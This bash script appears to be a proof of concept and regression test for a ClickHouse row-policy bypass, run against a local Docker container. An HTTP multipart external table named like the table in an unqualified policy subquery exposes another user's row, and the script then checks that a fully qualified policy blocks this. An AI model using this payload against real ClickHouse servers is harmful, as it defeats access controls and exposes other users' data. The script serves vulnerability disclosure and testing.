#!/usr/bin/env bash
set -euo pipefail

image="${1:-clickhouse/clickhouse-server:head}"
suffix="${RANDOM}-$$"
server="ch-row-policy-http-${suffix}"

cleanup() {
    docker rm -f "$server" >/dev/null 2>&1 || true
}
trap cleanup EXIT

docker run -d --name "$server" -p 127.0.0.1::8123 \
    -e CLICKHOUSE_SKIP_USER_SETUP=1 \
    "$image" >/dev/null

ready=0
for _ in $(seq 1 30); do
    if docker exec "$server" clickhouse-client --query 'SELECT 1' >/dev/null 2>&1; then
        ready=1
        break
    fi
    sleep 1
done
if [[ "$ready" != 1 ]]; then
    echo 'FAIL: ClickHouse did not become ready' >&2
    docker logs "$server" >&2
    exit 1
fi

docker exec -i "$server" clickhouse-client --multiquery <<'SQL'
CREATE TABLE default.secrets (id UInt64, payload String) ENGINE=MergeTree ORDER BY id;
INSERT INTO default.secrets VALUES (1, 'ATTACKER_VISIBLE'), (2, 'VICTIM_SECRET');
CREATE TABLE default.allowed_ids (username String, id UInt64) ENGINE=MergeTree ORDER BY (username, id);
INSERT INTO default.allowed_ids VALUES ('attacker', 1), ('victim', 2);
CREATE USER attacker IDENTIFIED WITH no_password;
GRANT SELECT ON default.secrets TO attacker;
GRANT SELECT ON default.allowed_ids TO attacker;
CREATE ROW POLICY isolate_secrets ON default.secrets
    USING id IN (SELECT id FROM allowed_ids WHERE username = currentUser())
    TO attacker;
SQL

port=$(docker port "$server" 8123/tcp | sed 's/.*://')
endpoint="http://127.0.0.1:${port}/"
version=$(docker exec "$server" clickhouse-client --query 'SELECT version()')
echo "ClickHouse version: $version"

baseline=$(curl -sS -H 'X-ClickHouse-User: attacker' \
    --data-binary 'SELECT id,payload FROM default.secrets ORDER BY id' "$endpoint")
if [[ "$baseline" == $'1\tATTACKER_VISIBLE' ]]; then
    echo "PASS: HTTP baseline returned only the attacker's row"
else
    echo 'FAIL: HTTP baseline did not return exactly the attacker row' >&2
    printf '%s\n' "$baseline" >&2
    exit 1
fi

collision=$(printf 'attacker\t2\n' | curl -sS \
    -H 'X-ClickHouse-User: attacker' \
    -F 'query=SELECT id,payload FROM default.secrets ORDER BY id' \
    -F 'allowed_ids_format=TSV' \
    -F 'allowed_ids_structure=username String,id UInt64' \
    -F 'allowed_ids=@-;filename=allowed_ids.tsv;type=text/tab-separated-values' \
    "$endpoint")
if [[ "$collision" == $'2\tVICTIM_SECRET' ]]; then
    echo 'PASS: HTTP multipart external table returned the attacker-chosen victim row'
else
    echo 'FAIL: HTTP multipart collision did not return the victim row' >&2
    printf '%s\n' "$collision" >&2
    exit 1
fi

docker exec -i "$server" clickhouse-client --multiquery <<'SQL'
DROP ROW POLICY isolate_secrets ON default.secrets;
CREATE ROW POLICY isolate_secrets ON default.secrets
    USING id IN (SELECT id FROM default.allowed_ids WHERE username = currentUser())
    TO attacker;
SQL

qualified=$(printf 'attacker\t2\n' | curl -sS \
    -H 'X-ClickHouse-User: attacker' \
    -F 'query=SELECT id,payload FROM default.secrets ORDER BY id' \
    -F 'allowed_ids_format=TSV' \
    -F 'allowed_ids_structure=username String,id UInt64' \
    -F 'allowed_ids=@-;filename=allowed_ids.tsv;type=text/tab-separated-values' \
    "$endpoint")
if [[ "$qualified" == "$baseline" ]]; then
    echo 'PASS: fully-qualified policy dependency resisted the HTTP payload'
else
    echo 'FAIL: fully-qualified policy dependency was affected over HTTP' >&2
    printf '%s\n' "$qualified" >&2
    exit 1
fi
